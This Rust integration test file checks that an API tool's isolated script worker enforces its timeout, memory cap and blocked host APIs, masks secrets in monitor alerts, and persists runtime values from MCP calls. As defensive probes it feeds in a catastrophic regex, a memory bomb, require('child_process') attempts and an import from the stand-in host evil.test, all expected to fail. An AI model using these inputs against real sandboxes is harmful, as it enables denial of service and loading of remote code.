//! A5b integration tests for isolated `cyberapi-bridge --script-worker` execution:
//! 1,000 ms SIGKILL timeout, 64 MiB `CapAllocator` OOM containment, `.env_clear()`
//! sandbox guarantees, >2 MiB body omission, multi-step scheduled monitors with
//! `pm.test` failure alerts, and `/v1/mcp` `send_api` runtime persistence.

use axum::Router;
use axum::body::Body;
use axum::extract::State;
use axum::http::{HeaderMap, Request, StatusCode, header};
use axum::routing::{get, post};
use cyberapi_bridge::script_worker::SubprocessScriptRunner;
use cyberapi_bridge::{Bridge, MonitorOptions};
use cyberapi_core::Timestamp;
use cyberapi_core::directory::NewMcpToken;
use cyberapi_core::model::{
    ApiCategory, ApiSetting, HttpMethod, HttpRequest, ProjectSettings, Variable, VariableCategory,
};
use cyberapi_core::monitor::{ChannelInput, ChannelKind, MonitorInput};
use cyberapi_core::run_record::{CheckKind, RunRecord, StepStatus};
use cyberapi_core::script::{
    MAX_BRIDGE_RESPONSE_BODY_FOR_SCRIPT, RuntimeValues, ScriptErrorKind, ScriptLayer, ScriptPhase, ScriptPhaseInput,
    ScriptResponseView, ScriptScope,
};
use cyberapi_core::sync::ProjectConfig;
use cyberapi_core::version::MODEL;
use cyberapi_core::{ItemId, VariableId};
use cyberapi_http::{NativeEngine, TargetPolicy};
use cyberapi_script::ScriptRunner as _;
use cyberapi_store::NewCollection;
use cyberapi_store_bridge::{Call, MODEL_HEADER, Reply, STORE_PATH};
use cyberapi_store_sql::SqlStore;
use http_body_util::BodyExt as _;
use ipnet::IpNet;
use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use tower::ServiceExt as _;

const SETUP_TOKEN: &str = "scripts-setup-token";

fn worker_runner() -> SubprocessScriptRunner {
    SubprocessScriptRunner::with_worker_exe(PathBuf::from(env!("CARGO_BIN_EXE_cyberapi-bridge")), 4)
}

#[tokio::test]
async fn worker_kills_catastrophic_regex_after_1000ms_timeout() {
    let runner = worker_runner();
    let started = std::time::Instant::now();
    let out = runner
        .run_phase(ScriptPhaseInput {
            phase: ScriptPhase::PreRequest,
            layers: vec![ScriptLayer {
                scope: ScriptScope::Project,
                source: r#"/(a+)+$/.test("a".repeat(29) + "!");"#.to_string(),
            }],
            ..Default::default()
        })
        .await;
    let err = out.error.expect("expected timeout error");
    assert_eq!(err.kind, ScriptErrorKind::Timeout, "{err:?}");
    assert!(
        started.elapsed() < std::time::Duration::from_secs(5),
        "worker timeout took {:?}",
        started.elapsed()
    );
}

#[tokio::test]
async fn worker_terminates_memory_bomb_at_64mib_cap() {
    let runner = worker_runner();
    let out = runner
        .run_phase(ScriptPhaseInput {
            phase: ScriptPhase::PreRequest,
            layers: vec![ScriptLayer {
                scope: ScriptScope::Project,
                // Doubles up past the 64 MiB CapAllocator limit inside --script-worker.
                source: r#"let s = "x".repeat(1024); for (let i = 0; i < 20; i++) { s = s + s; }"#.to_string(),
            }],
            ..Default::default()
        })
        .await;
    let err = out.error.expect("expected OOM MemoryLimit error");
    assert_eq!(err.kind, ScriptErrorKind::MemoryLimit, "{err:?}");
}

#[tokio::test]
async fn worker_denies_env_and_host_apis() {
    let runner = worker_runner();
    let out = runner
        .run_phase(ScriptPhaseInput {
            phase: ScriptPhase::PreRequest,
            layers: vec![ScriptLayer {
                scope: ScriptScope::Project,
                source: r#"
                    pm.environment.set("has_process", String(typeof process));
                    try { require("fs"); } catch (e) { pm.environment.set("fs_err", e.message); }
                    try { require("child_process"); } catch (e) { pm.environment.set("cp_err", e.message); }
                "#
                .to_string(),
            }],
            ..Default::default()
        })
        .await;
    assert!(out.error.is_none(), "{:?}", out.error);
    assert_eq!(out.runtime.get("has_process"), Some("undefined"));
    assert!(
        out.runtime
            .get("fs_err")
            .is_some_and(|msg| msg.contains("[forbidden-api]"))
    );
    assert!(
        out.runtime
            .get("cp_err")
            .is_some_and(|msg| msg.contains("[forbidden-api]"))
    );
}

#[tokio::test]
async fn worker_omits_response_bodies_above_2mib() {
    let runner = worker_runner();
    let huge = vec![b'a'; MAX_BRIDGE_RESPONSE_BODY_FOR_SCRIPT + 1024];
    let out = runner
        .run_phase(ScriptPhaseInput {
            phase: ScriptPhase::PostResponse,
            layers: vec![ScriptLayer {
                scope: ScriptScope::Project,
                source: r#"
                    pm.test("status stays available", () => { pm.response.to.have.status(200); });
                    try { pm.response.text(); } catch (e) { pm.environment.set("omitted_err", e.message); }
                "#
                .to_string(),
            }],
            response: Some(ScriptResponseView {
                status: 200,
                status_text: "OK".to_string(),
                body_size: huge.len() as u64,
                body: huge,
                ..Default::default()
            }),
            ..Default::default()
        })
        .await;
    assert!(out.error.is_none(), "{:?}", out.error);
    assert_eq!(out.tests.len(), 1);
    assert!(out.tests[0].passed, "{:?}", out.tests[0]);
    assert!(
        out.runtime.get("omitted_err").is_some_and(|msg| !msg.is_empty()),
        "expected omitted-body error on pm.response.text(): {:?}",
        out.runtime
    );
}

#[tokio::test]
async fn worker_evaluates_shared_script_template_calls_and_blocks_import() {
    use cyberapi_core::script::{SharedTemplateCall, SharedTemplateOutcome};

    let runner = worker_runner();
    let out = runner
        .run_phase(ScriptPhaseInput {
            phase: ScriptPhase::PreRequest,
            shared_layers: vec![
                ScriptLayer {
                    scope: ScriptScope::Project,
                    source: "export function fmt(x) { return '[' + x + ']'; }".into(),
                },
                ScriptLayer {
                    scope: ScriptScope::Folder {
                        id: ItemId::new("f1"),
                        name: "Auth".into(),
                    },
                    source: "export function sign(a, b) { return fmt(a + ':' + b); }".into(),
                },
            ],
            template_calls: vec![SharedTemplateCall {
                name: "sign".into(),
                args: vec!["u1".into(), "ok".into()],
            }],
            ..Default::default()
        })
        .await;
    assert_eq!(out.error, None);
    assert_eq!(out.template_results, [SharedTemplateOutcome::Value("[u1:ok]".into())]);

    let blocked = runner
        .run_phase(ScriptPhaseInput {
            phase: ScriptPhase::PreRequest,
            shared_layers: vec![ScriptLayer {
                scope: ScriptScope::Project,
                source: "import x from 'https://evil.test/x.js'; export function sign() { return x; }".into(),
            }],
            template_calls: vec![SharedTemplateCall {
                name: "sign".into(),
                args: vec![],
            }],
            ..Default::default()
        })
        .await;
    assert_eq!(blocked.error.expect("blocked").kind, ScriptErrorKind::ForbiddenApi);
}

async fn isolated_postgres(name_prefix: &str) -> Option<SqlStore> {
    let Ok(url) = std::env::var("CYBERAPI_TEST_POSTGRES") else {
        eprintln!("skipped: CYBERAPI_TEST_POSTGRES is not set");
        return None;
    };
    sqlx::any::install_default_drivers();
    let name = format!("{name_prefix}_{}", ulid::Ulid::generate().to_string().to_lowercase());
    let admin = sqlx::AnyPool::connect(&url).await.expect("connect");
    sqlx::query(sqlx::AssertSqlSafe(format!("CREATE DATABASE {name}")))
        .execute(&admin)
        .await
        .expect("create test database");
    let (server, _) = url.rsplit_once('/').expect("db in url");
    Some(
        SqlStore::connect(&format!("{server}/{name}"))
            .await
            .expect("connect isolated db"),
    )
}

async fn setup_admin(app: &Router) -> String {
    let body = json!({
        "token": SETUP_TOKEN,
        "name": "ann",
        "displayName": "Ann",
        "password": "password-123"
    })
    .to_string();
    let req = Request::builder()
        .method("POST")
        .uri("/v1/setup")
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(body))
        .expect("request");
    let resp = app.clone().oneshot(req).await.expect("setup");
    assert_eq!(resp.status(), StatusCode::OK);
    resp.headers()
        .get(header::SET_COOKIE)
        .and_then(|v| v.to_str().ok())
        .expect("cookie")
        .split(';')
        .next()
        .expect("pair")
        .to_string()
}

async fn store_rpc<T: serde::de::DeserializeOwned>(app: &Router, cookie: &str, call: Call) -> T {
    let req = Request::builder()
        .method("POST")
        .uri(STORE_PATH)
        .header(header::CONTENT_TYPE, "application/json")
        .header(header::COOKIE, cookie)
        .header(MODEL_HEADER, MODEL.to_string())
        .body(Body::from(serde_json::to_vec(&call).expect("json")))
        .expect("req");
    let resp = app.clone().oneshot(req).await.expect("rpc");
    assert_eq!(resp.status(), StatusCode::OK);
    let bytes = resp.into_body().collect().await.expect("body").to_bytes();
    match serde_json::from_slice::<Reply>(&bytes).expect("reply") {
        Reply::Ok(val) => serde_json::from_value(val).expect("decode"),
        Reply::Err(err) => panic!("unexpected store error: {err:?}"),
    }
}

#[derive(Clone, Default)]
struct ScriptMockState {
    seen_auth: Arc<Mutex<Vec<Option<String>>>>,
    seen_header: Arc<Mutex<Vec<Option<String>>>>,
    webhooks: Arc<Mutex<Vec<Value>>>,
}

async fn login_handler() -> axum::Json<Value> {
    axum::Json(json!({ "issued": "step1-tok-99" }))
}

async fn use_token_handler(State(state): State<ScriptMockState>, headers: HeaderMap) -> axum::Json<Value> {
    let auth = headers
        .get(header::AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
        .map(str::to_string);
    let sig = headers
        .get("x-script-sig")
        .and_then(|v| v.to_str().ok())
        .map(str::to_string);
    state.seen_auth.lock().expect("auth").push(auth);
    state.seen_header.lock().expect("sig").push(sig);
    axum::Json(json!({ "ok": true }))
}

async fn webhook_handler(State(state): State<ScriptMockState>, axum::Json(payload): axum::Json<Value>) -> StatusCode {
    state.webhooks.lock().expect("hooks").push(payload);
    StatusCode::OK
}

#[tokio::test]
async fn postgres_monitor_threads_script_runtime_and_masks_script_test_failure_alert() {
    let Some(store) = isolated_postgres("a5b_mon_pg").await else {
        return;
    };

    let mock_state = ScriptMockState::default();
    let mock_router = Router::new()
        .route("/login", post(login_handler))
        .route("/use", get(use_token_handler))
        .route("/hook", post(webhook_handler))
        .with_state(mock_state.clone());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    tokio::spawn(async move {
        let _ = axum::serve(listener, mock_router).await;
    });
    let base = format!("http://{addr}");

    let temp_dir = tempfile::tempdir().expect("tempdir");
    let key_path = temp_dir.path().join("mon.key");
    std::fs::write(&key_path, "b7".repeat(32)).expect("key");

    let loopback: IpNet = "127.0.0.1/32".parse().expect("cidr");
    let engine = Arc::new(NativeEngine::new(
        tokio::runtime::Handle::current(),
        TargetPolicy::PublicOnly {
            allowed: vec![loopback],
        },
    ));
    let bridge = Bridge::new(store.clone(), engine, SETUP_TOKEN.into(), false, String::new(), 8)
        .with_script_worker_exe(PathBuf::from(env!("CARGO_BIN_EXE_cyberapi-bridge")), 8)
        .expect("worker")
        .with_monitors(MonitorOptions {
            key_file: Some(key_path),
            min_interval_secs: 300,
            keep_runs: 10,
            public_url: Some("https://api.example.test".into()),
        })
        .expect("monitors");
    let app = bridge.router(None);
    let cookie = setup_admin(&app).await;

    let collection: cyberapi_core::model::Collection = store_rpc(
        &app,
        &cookie,
        Call::CollectionsCreate {
            input: NewCollection {
                name: "MonScripts".into(),
                ..Default::default()
            },
        },
    )
    .await;

    let secret_var_id = VariableId::new("01MONSECRETVAR000000000001");
    let step1_id = ItemId::new("01MONAPI000000000000000001");
    let step2_id = ItemId::new("01MONAPI000000000000000002");

    let mut config = ProjectConfig {
        name: "MonScripts".into(),
        apis: vec![
            ApiSetting {
                id: step1_id.clone(),
                collection: collection.id.clone(),
                name: "Step 1 Login".into(),
                category: ApiCategory::Http,
                request: HttpRequest {
                    method: HttpMethod::Post,
                    uri: format!("{base}/login"),
                    post_response_script: r#"
                        const data = pm.response.json();
                        pm.environment.set("ephemeral_tok", data.issued);
                        pm.test("step1 ok", () => { pm.response.to.have.status(200); });
                    "#
                    .to_string(),
                    ..Default::default()
                },
                ..Default::default()
            },
            ApiSetting {
                id: step2_id.clone(),
                collection: collection.id.clone(),
                name: "Step 2 Use".into(),
                category: ApiCategory::Http,
                request: HttpRequest {
                    method: HttpMethod::Get,
                    uri: format!("{base}/use"),
                    pre_request_script: r#"
                        const tok = pm.environment.get("ephemeral_tok");
                        pm.request.headers.upsert({ key: "Authorization", value: "Bearer " + tok });
                    "#
                    .to_string(),
                    post_response_script: r#"
                        const secret = pm.environment.get("MON_SECRET");
                        pm.test("must fail with masked secret", () => {
                            pm.expect("got_" + secret).to.equal("other");
                        });
                    "#
                    .to_string(),
                    ..Default::default()
                },
                ..Default::default()
            },
        ],
        top_order: vec![step1_id.clone(), step2_id.clone()],
        variables: vec![Variable {
            id: secret_var_id.clone(),
            collection: collection.id.clone(),
            category: VariableCategory::Custom,
            name: "MON_SECRET".into(),
            value: String::new(),
            enabled: true,
            environment: None,
            created_at: Timestamp::default(),
            updated_at: Timestamp::default(),
        }],
        ..Default::default()
    };
    config.settings.secret_variables = vec![secret_var_id.clone()];
    let _: u64 = store_rpc(
        &app,
        &cookie,
        Call::TreeReplace {
            collection: collection.id.clone(),
            config,
            base: None,
        },
    )
    .await;

    let channel: cyberapi_core::monitor::NotificationChannel = store_rpc(
        &app,
        &cookie,
        Call::ChannelsCreate {
            collection: collection.id.clone(),
            input: ChannelInput {
                name: "Alerts".into(),
                kind: ChannelKind::Webhook,
                url: format!("{base}/hook"),
                on_monitor: true,
                on_project_change: false,
                enabled: true,
            },
        },
    )
    .await;

    let mut creds = BTreeMap::new();
    creds.insert(secret_var_id, "mon-top-secret-xyz".into());
    let monitor: cyberapi_core::monitor::Monitor = store_rpc(
        &app,
        &cookie,
        Call::MonitorsCreate {
            collection: collection.id.clone(),
            input: MonitorInput {
                name: "Script Monitor".into(),
                cron: "*/5 * * * *".into(),
                channel_ids: vec![channel.id],
                enabled: true,
                set_credentials: creds,
                ..Default::default()
            },
        },
    )
    .await;

    let run: RunRecord = store_rpc(
        &app,
        &cookie,
        Call::MonitorsTrigger {
            collection: collection.id.clone(),
            id: monitor.id,
        },
    )
    .await;
    assert_eq!(run.passed, 1);
    assert_eq!(run.failed, 1);
    assert_eq!(run.steps[0].outcome, StepStatus::Passed);
    assert_eq!(run.steps[1].outcome, StepStatus::Failed);
    let script_check = run.steps[1]
        .checks
        .iter()
        .find(|c| c.kind == CheckKind::ScriptTest)
        .expect("CheckKind::ScriptTest recorded");
    assert!(!script_check.passed);
    let check_text = format!("{script_check:?}");
    assert!(
        !check_text.contains("mon-top-secret-xyz"),
        "secret leaked: {check_text}"
    );

    assert_eq!(
        mock_state.seen_auth.lock().expect("auth").as_slice(),
        &[Some("Bearer step1-tok-99".to_string())],
        "step 2 pre-script must receive runtime value set by step 1 post-script"
    );

    // Monitor execution must NOT persist runtime_values into user prefs.
    let ann_rt: RuntimeValues = store_rpc(
        &app,
        &cookie,
        Call::PrefsRuntimeValues {
            collection: collection.id.clone(),
        },
    )
    .await;
    assert!(ann_rt.is_empty(), "monitor polluted prefs runtime: {ann_rt:?}");

    bridge.flush_notifications().await;
    let hooks = mock_state.webhooks.lock().expect("hooks");
    assert_eq!(hooks.len(), 1, "expected failing alert webhook");
    let hook_str = serde_json::to_string(&hooks[0]).expect("hook json");
    assert!(
        !hook_str.contains("mon-top-secret-xyz"),
        "webhook leaked secret: {hook_str}"
    );
}

#[tokio::test]
async fn postgres_mcp_send_api_runs_isolated_worker_and_persists_runtime_values() {
    let Some(store) = isolated_postgres("a5b_mcp_pg").await else {
        return;
    };

    let mock_state = ScriptMockState::default();
    let mock_router = Router::new()
        .route("/use", get(use_token_handler))
        .with_state(mock_state.clone());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    tokio::spawn(async move {
        let _ = axum::serve(listener, mock_router).await;
    });
    let base = format!("http://{addr}");

    let loopback: IpNet = "127.0.0.1/32".parse().expect("cidr");
    let engine = Arc::new(NativeEngine::new(
        tokio::runtime::Handle::current(),
        TargetPolicy::PublicOnly {
            allowed: vec![loopback],
        },
    ));
    let bridge = Bridge::new(store.clone(), engine, SETUP_TOKEN.into(), false, String::new(), 8)
        .with_script_worker_exe(PathBuf::from(env!("CARGO_BIN_EXE_cyberapi-bridge")), 8)
        .expect("worker");
    let app = bridge.router(None);
    let cookie = setup_admin(&app).await;

    let collection: cyberapi_core::model::Collection = store_rpc(
        &app,
        &cookie,
        Call::CollectionsCreate {
            input: NewCollection {
                name: "McpScripts".into(),
                ..Default::default()
            },
        },
    )
    .await;
    let api_id = ItemId::new("01MCPAPI000000000000000001");
    let config = ProjectConfig {
        name: "McpScripts".into(),
        apis: vec![ApiSetting {
            id: api_id.clone(),
            collection: collection.id.clone(),
            name: "Signed Endpoint".into(),
            category: ApiCategory::Http,
            request: HttpRequest {
                method: HttpMethod::Get,
                uri: format!("{base}/use"),
                pre_request_script: r#"
                    const sig = CryptoJS.HmacSHA256("hello", "k").toString(CryptoJS.enc.Hex);
                    pm.request.headers.upsert({ key: "X-Script-Sig", value: sig });
                "#
                .to_string(),
                post_response_script: r#"
                    console.log("mcp ok");
                    pm.environment.set("mcp_saved", "persisted-42");
                    pm.test("response ok", () => { pm.response.to.have.status(200); });
                "#
                .to_string(),
                ..Default::default()
            },
            ..Default::default()
        }],
        top_order: vec![api_id.clone()],
        ..Default::default()
    };
    let rev_before: u64 = store_rpc(
        &app,
        &cookie,
        Call::TreeReplace {
            collection: collection.id.clone(),
            config,
            base: None,
        },
    )
    .await;

    let issued: cyberapi_core::directory::IssuedMcpToken = store_rpc(
        &app,
        &cookie,
        Call::DirectoryIssueMcpToken {
            input: NewMcpToken {
                name: "ci".into(),
                days: Some(30),
                can_send: true,
                can_write: false,
            },
        },
    )
    .await;

    let rpc = json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": {
            "name": "send_api",
            "arguments": {
                "project": collection.id,
                "api": api_id,
            }
        }
    });
    let mcp_req = Request::builder()
        .method("POST")
        .uri("/v1/mcp")
        .header(header::CONTENT_TYPE, "application/json")
        .header(header::AUTHORIZATION, format!("Bearer {}", issued.secret))
        .body(Body::from(rpc.to_string()))
        .expect("mcp req");
    let mcp_resp = app.clone().oneshot(mcp_req).await.expect("mcp resp");
    assert_eq!(mcp_resp.status(), StatusCode::OK);
    let body_bytes = mcp_resp.into_body().collect().await.expect("body").to_bytes();
    let rpc_json: Value = serde_json::from_slice(&body_bytes).expect("rpc json");
    let result = &rpc_json["result"];
    assert_ne!(result["isError"], json!(true), "{rpc_json}");
    let text = result["content"][0]["text"].as_str().expect("text");
    let payload: Value = serde_json::from_str(text).expect("tool json");
    assert_eq!(payload["scriptTests"][0]["name"], "response ok");
    assert_eq!(payload["scriptTests"][0]["passed"], true);
    assert!(
        payload["console"]
            .as_array()
            .is_some_and(|arr| arr.iter().any(|e| e["message"] == "mcp ok")),
        "missing console entry: {payload}"
    );
    assert!(
        mock_state.seen_header.lock().expect("sig")[0]
            .as_deref()
            .is_some_and(|s| s.len() == 64),
        "expected HMAC-SHA256 hex header from worker"
    );

    let persisted: RuntimeValues = store_rpc(
        &app,
        &cookie,
        Call::PrefsRuntimeValues {
            collection: collection.id.clone(),
        },
    )
    .await;
    assert_eq!(persisted.get("mcp_saved"), Some("persisted-42"));

    let rev_after: u64 = store_rpc::<cyberapi_core::sync::ConfigAt>(
        &app,
        &cookie,
        Call::TreeConfig {
            collection: collection.id,
        },
    )
    .await
    .revision;
    assert_eq!(rev_after, rev_before, "MCP send_api must not bump project revision");
}

#[tokio::test]
async fn postgres_bridge_worker_executes_shared_script_templates_for_mcp_and_monitors() {
    let Some(store) = isolated_postgres("a13_shared_pg").await else {
        return;
    };

    let mock_state = ScriptMockState::default();
    let mock_router = Router::new()
        .route("/use", get(use_token_handler))
        .with_state(mock_state.clone());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    tokio::spawn(async move {
        let _ = axum::serve(listener, mock_router).await;
    });
    let base = format!("http://{addr}");
    let loopback: IpNet = "127.0.0.1/32".parse().expect("loopback");

    let key_dir = tempfile::tempdir().expect("key dir");
    let key_path = key_dir.path().join("monitor.key");
    std::fs::write(&key_path, "b7".repeat(32)).expect("key");

    let engine = Arc::new(NativeEngine::new(
        tokio::runtime::Handle::current(),
        TargetPolicy::PublicOnly {
            allowed: vec![loopback],
        },
    ));
    let bridge = Bridge::new(store.clone(), engine, SETUP_TOKEN.into(), false, String::new(), 8)
        .with_monitors(MonitorOptions {
            key_file: Some(key_path),
            min_interval_secs: 300,
            keep_runs: 10,
            public_url: Some("https://api.example.test".into()),
        })
        .expect("monitors")
        .with_script_worker_exe(PathBuf::from(env!("CARGO_BIN_EXE_cyberapi-bridge")), 8)
        .expect("worker");
    let app = bridge.router(None);
    let cookie = setup_admin(&app).await;

    let collection: cyberapi_core::model::Collection = store_rpc(
        &app,
        &cookie,
        Call::CollectionsCreate {
            input: NewCollection {
                name: "SharedBridge".into(),
                ..Default::default()
            },
        },
    )
    .await;
    let api_id = ItemId::new("01SHAPI0000000000000000001");
    let config = ProjectConfig {
        name: "SharedBridge".into(),
        settings: ProjectSettings {
            shared_script: r#"
                export function sign(payload) {
                    return CryptoJS.HmacSHA256(payload, "k").toString(CryptoJS.enc.Hex);
                }
            "#
            .to_string(),
            ..Default::default()
        },
        apis: vec![ApiSetting {
            id: api_id.clone(),
            collection: collection.id.clone(),
            name: "Signed".into(),
            category: ApiCategory::Http,
            request: HttpRequest {
                method: HttpMethod::Get,
                uri: format!("{base}/use"),
                headers: vec![cyberapi_core::model::KvParam {
                    key: "X-Script-Sig".into(),
                    value: "{{sign(hello)}}".into(),
                    enabled: true,
                    ..Default::default()
                }],
                ..Default::default()
            },
            ..Default::default()
        }],
        top_order: vec![api_id.clone()],
        ..Default::default()
    };
    store_rpc::<u64>(
        &app,
        &cookie,
        Call::TreeReplace {
            collection: collection.id.clone(),
            config,
            base: None,
        },
    )
    .await;

    // 1. MCP send_api resolves shared-script template call in --script-worker
    let issued: cyberapi_core::directory::IssuedMcpToken = store_rpc(
        &app,
        &cookie,
        Call::DirectoryIssueMcpToken {
            input: NewMcpToken {
                name: "shared".into(),
                days: Some(30),
                can_send: true,
                can_write: false,
            },
        },
    )
    .await;
    let rpc = json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": {
            "name": "send_api",
            "arguments": {
                "project": collection.id,
                "api": api_id,
            }
        }
    });
    let mcp_req = Request::builder()
        .method("POST")
        .uri("/v1/mcp")
        .header(header::CONTENT_TYPE, "application/json")
        .header(header::AUTHORIZATION, format!("Bearer {}", issued.secret))
        .body(Body::from(rpc.to_string()))
        .expect("mcp req");
    let mcp_resp = app.clone().oneshot(mcp_req).await.expect("mcp resp");
    assert_eq!(mcp_resp.status(), StatusCode::OK);
    let body_bytes = mcp_resp.into_body().collect().await.expect("body").to_bytes();
    let rpc_json: Value = serde_json::from_slice(&body_bytes).expect("rpc json");
    assert_ne!(rpc_json["result"]["isError"], json!(true), "{rpc_json}");
    assert_eq!(mock_state.seen_header.lock().expect("sig").len(), 1);
    assert!(
        mock_state.seen_header.lock().expect("sig")[0]
            .as_deref()
            .is_some_and(|s| s.len() == 64),
        "expected HMAC-SHA256 hex header from shared template in worker"
    );

    // 2. Monitor run executes shared-script template call in --script-worker
    let monitor: cyberapi_core::monitor::Monitor = store_rpc(
        &app,
        &cookie,
        Call::MonitorsCreate {
            collection: collection.id.clone(),
            input: MonitorInput {
                name: "Shared Monitor".into(),
                cron: "*/5 * * * *".into(),
                enabled: true,
                ..Default::default()
            },
        },
    )
    .await;
    let record: RunRecord = store_rpc(
        &app,
        &cookie,
        Call::MonitorsTrigger {
            collection: collection.id,
            id: monitor.id,
        },
    )
    .await;
    assert_eq!(record.steps.len(), 1);
    assert_eq!(record.steps[0].outcome, StepStatus::Passed);
    assert_eq!(mock_state.seen_header.lock().expect("sig").len(), 2);
}
